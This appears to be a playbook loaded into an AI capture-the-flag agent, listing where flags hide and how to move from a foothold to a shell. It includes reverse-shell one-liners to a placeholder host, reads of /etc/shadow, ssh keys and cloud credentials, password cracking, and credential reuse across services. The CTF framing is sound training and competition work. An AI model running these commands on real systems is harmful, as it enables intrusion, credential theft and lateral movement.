# Flag Hunt — the universal flag-acquisition skill

Every challenge ends the same way: a `word{...}`-shaped string leaves your
hands and the platform judges it. This playbook maps where flags hide and how
to move from "foothold" to "flag in hand". **Loaded on every challenge.**

## Where flags hide — run the list down, don't stop at the first hit
- **Filesystem**: `/flag*`, `/root`, `/home/*`, `/var/www`, `/opt`, `/tmp`,
  `/srv`; `find / -xdev -iname '*flag*' 2>/dev/null`; dotfiles everywhere;
  inside any git repo you land in: `git log -p`, `git diff HEAD~1`.
- **Runtime**: `env`, `/proc/1/environ`, `/proc/self/environ`; the vuln's own
  echo point (SSTI/command-injection/XXE output channels often print it).
- **Data layer**: SQL — `SHOW DATABASES` → tables/columns named `flag`
  (sqlmap `--sql-query` can dump it directly); sqlite — `.tables`/`.dump`;
  redis — `KEYS *`; config files — `grep -ri flag /var/www 2>/dev/null | head`.
- **Transport**: HTTP response **headers**, cookies, redirect Location, error
  pages, robots.txt/sitemap.xml, JWT payload claims, HTML comments, meta tags.
- **Binary/media**: `strings -el <binary>`, EXIF (`exiftool`, `identify -verbose`),
  stego (zsteg/binwalk), pcap streams (`tcpdump -r`, `strings pcap`), zip/rar
  comments, PNG appended data (binwalk).
- **After every privilege escalation or new host**: re-run this checklist — multi-flag
  challenges hide later flags behind earlier wins.

## From vuln to shell — stabilize, then hunt
- Blind injection / webshell → upgrade to a real shell when interactivity is
  needed: `python3 -c 'import pty; pty.spawn("/bin/bash")'`, `script -q
  /dev/null`, or reverse shell (`bash -i >& /dev/tcp/<you>/<port> 0>&1`,
  `nc -e /bin/sh <you> <port>`); background long jobs with shell(background).
- Non-shell channels (Jenkins script console, MSSQL xp_cmdshell, cron, log
  poisoning): adapt enumeration commands to that channel; upgrade to reverse
  shell only when you need file transfer or interactivity.
- Any binary that can spawn a shell is a privesc candidate:
  `kb_lookup("<binary>")` → GTFOBins recipe in one call.

## Credentials are flags too
- Search systematically, never at the first hit: `/etc/shadow`, ssh keys
  (`id_rsa`, `*.pem`), `.bash_history`, `.env`, app configs
  (`grep -ri 'password\|passwd\|secret\|api_key' /var/www /opt /etc 2>/dev/null`),
  docker env files, cloud creds (`~/.aws`, `~/.config/gcloud`).
- Hashes: identify the type, then `john --wordlist=/usr/share/wordlists/passwords.txt`
  (or hashcat with the matching mode); cracked passwords go to the vault.
- **Credential × host reuse matrix**: every cracked password/key gets tried
  against every reachable service (ssh, smb, mysql, redis, admin panels) —
  not just the one you found it on.

## Localhost services
`ss -tlnp` on the box: anything on 127.0.0.1 was invisible to your external
scan — curl/mysql/redis it from inside; unauth panels and old daemons hide flags.

## Discipline
- Flag shapes you learn feed the flag-shape learner; credential lines feed the
  vault — write both into the notes ledger (ASSETS/FACTS), then move to the next challenge.
- **Near-miss discipline**: a rejected flag is a signal, not garbage — record
  WHERE it came from (which output line), then dig one level deeper into that
  line (deeper path/param/host). Reformatting the same token and resubmitting
  is not a second attempt; it is the same attempt twice.
- Found a flag: `report_flag` **immediately** (platform verdict is truth; wrong
  guesses cost nothing), then keep hunting — remaining_flags may be > 1.
- Stuck on placement? `kb_lookup("")` for the KB catalog, then
  `kb_lookup("<technique>")` — 1293 files of recipes and playbooks are baked in.
